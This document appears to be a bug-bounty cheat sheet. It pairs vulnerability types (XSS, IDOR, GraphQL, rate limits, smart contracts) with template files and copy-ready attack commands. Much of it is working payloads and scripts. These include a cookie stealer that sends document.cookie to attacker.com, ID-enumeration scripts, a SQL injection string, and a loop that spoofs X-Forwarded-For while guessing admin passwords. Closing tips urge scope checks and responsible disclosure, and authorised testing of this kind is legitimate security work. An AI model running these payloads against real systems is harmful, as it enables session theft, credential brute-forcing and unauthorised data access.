# Quick Reference - PoC Templates Cheat Sheet

## 🎯 Template Selection Guide

### I found XSS → Which template?

```
Input reflects immediately? → reflected-xss-template.md
Input is stored in database? → stored-xss-template.md  
Client-side JavaScript issue? → dom-xss-template.md
CSP is blocking me? → csp-bypass-template.md
```

### I found IDOR → Which template?

```
Sequential IDs (1, 2, 3)? → sequential-id-template.md
UUIDs/GUIDs? → uuid-bruteforce-template.md
```

### I found API Issues → Which template?

```
GraphQL endpoint? → graphql-injection-template.md
Rate limit issues? → rate-limit-bypass-template.md
```

### I found OAuth Issues → Which template?

```
OAuth authorization flow? → code-interception-template.md
```

### I found Smart Contract Issues → Which template?

```
DEX/DeFi front-running? → mev-frontrunning-template.md
External call before state update? → reentrancy-attack-template.md
```

## ⚡ Quick Commands

### XSS Testing
```bash
# Basic test
curl "https://target.com/search?q=<script>alert(1)</script>"

# Reflected XSS
curl "https://target.com/?param=<img src=x onerror=alert(1)>"

# DOM XSS (check browser console)
# Open: https://target.com/#<img src=x onerror=alert(1)>
```

### IDOR Testing
```bash
# Sequential ID
curl -H "Authorization: Bearer TOKEN" https://api.target.com/invoice/12345
curl -H "Authorization: Bearer TOKEN" https://api.target.com/invoice/12346

# Python quick test
python3 -c "import requests; [print(f'{i}: {requests.get(f\"https://api.target.com/resource/{i}\").status_code}') for i in range(1,100)]"
```

### GraphQL Testing
```bash
# Introspection
curl 'https://api.target.com/graphql' -H 'Content-Type: application/json' \
  --data '{"query":"{ __schema { types { name } } }"}'

# IDOR test
curl 'https://api.target.com/graphql' -H 'Content-Type: application/json' \
  --data '{"query":"{ user(id: 123) { email } }"}'
```

### Rate Limit Bypass
```bash
# Header bypass
for i in {1..100}; do
  curl -H "X-Forwarded-For: 1.2.3.$i" https://api.target.com/endpoint
done

# Case manipulation
curl https://target.com/api/endpoint
curl https://target.com/API/endpoint
curl https://target.com/Api/endpoint
```

### Smart Contract Testing
```bash
# Check for reentrancy with Slither
slither Contract.sol --detect reentrancy-eth

# Run Foundry test
forge test -vvv --match-test testReentrancy
```

## 📝 Quick PoC Scripts

### XSS Cookie Stealer
```html
<script>
fetch('https://attacker.com/log?c='+document.cookie);
</script>
```

### IDOR Enumerator
```python
import requests
for i in range(1, 1000):
    r = requests.get(f'https://api.target.com/user/{i}', 
                     headers={'Authorization': 'Bearer TOKEN'})
    if r.status_code == 200:
        print(f'[+] Found: {i}')
```

### GraphQL Batch IDOR
```graphql
query {
  u1: user(id: 1) { email }
  u2: user(id: 2) { email }
  u3: user(id: 3) { email }
  # ... continue
}
```

### Rate Limit Bypass
```python
import requests
for i in range(100):
    headers = {'X-Forwarded-For': f'10.0.{i//256}.{i%256}'}
    r = requests.post('https://api.target.com/login',
                      data={'user': 'admin', 'pass': f'pass{i}'},
                      headers=headers)
```

## 🎨 CVSS Quick Reference

```
Critical (9.0-10.0): Stored XSS, OAuth takeover, Reentrancy
High (7.0-8.9): Reflected XSS, IDOR, GraphQL injection, MEV
Medium (4.0-6.9): Rate limit bypass, Info disclosure
Low (0.1-3.9): Minor config issues
```

## 📊 Template Statistics

- **Total Templates:** 12
- **Categories:** 5 (XSS, IDOR, OAuth, API, Smart Contracts)
- **Total Size:** ~196KB
- **Code Examples:** 60+ working scripts
- **Languages:** Python, JavaScript, Solidity, Bash

## 🔥 Most Common Payloads

### XSS
```javascript
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg/onload=alert(1)>
"><script>alert(1)</script>
javascript:alert(1)
```

### SQL Injection (via GraphQL)
```graphql
query { users(search: "' OR '1'='1") { id } }
```

### Header Injection
```http
X-Forwarded-For: 1.2.3.4
X-Real-IP: 1.2.3.4
Client-IP: 1.2.3.4
```

## 📁 File Locations

```
/home/x/GlassseyeOS/poc-templates/
├── xss/
│   ├── reflected-xss-template.md
│   ├── stored-xss-template.md
│   ├── dom-xss-template.md
│   └── csp-bypass-template.md
├── idor/
│   ├── sequential-id-template.md
│   └── uuid-bruteforce-template.md
├── oauth/
│   └── code-interception-template.md
├── api/
│   ├── graphql-injection-template.md
│   └── rate-limit-bypass-template.md
├── smart-contracts/
│   ├── mev-frontrunning-template.md
│   └── reentrancy-attack-template.md
├── README.md
└── QUICK_REFERENCE.md (this file)
```

## 🚀 Workflow

1. **Find vulnerability** → Identify type
2. **Select template** → Use guide above
3. **Copy template** → `cp template.md my-finding.md`
4. **Customize** → Fill in target details
5. **Add PoC** → Include working code
6. **Calculate CVSS** → Use CVSS calculator
7. **Report** → Submit to program

## 🛠️ Essential Tools

```bash
# XSS
xsstrike -u "https://target.com/?q=test"
dalfox url https://target.com

# IDOR
burpsuite  # Use Intruder
python3 idor-scanner.py

# GraphQL
graphqlmap -u https://api.target.com/graphql
graphql-voyager

# Smart Contracts
slither Contract.sol
mythril analyze Contract.sol
```

## 💡 Pro Tips

1. **Always test in scope** - Verify target is in program scope
2. **Document everything** - Screenshots, requests, responses
3. **Clean up after** - Remove test data
4. **Be ethical** - Follow responsible disclosure
5. **Read program rules** - Some exclude certain vuln types

## 🎯 Bug Bounty Platforms

- **HackerOne:** https://hackerone.com
- **Bugcrowd:** https://bugcrowd.com
- **Intigriti:** https://intigriti.com
- **YesWeHack:** https://yeswehack.com
- **Immunefi:** https://immunefi.com (smart contracts)

---

**Quick Reference Version:** 1.0  
**Last Updated:** 2025-01-XX  
**For:** Bug Bounty Hunting & Security Research
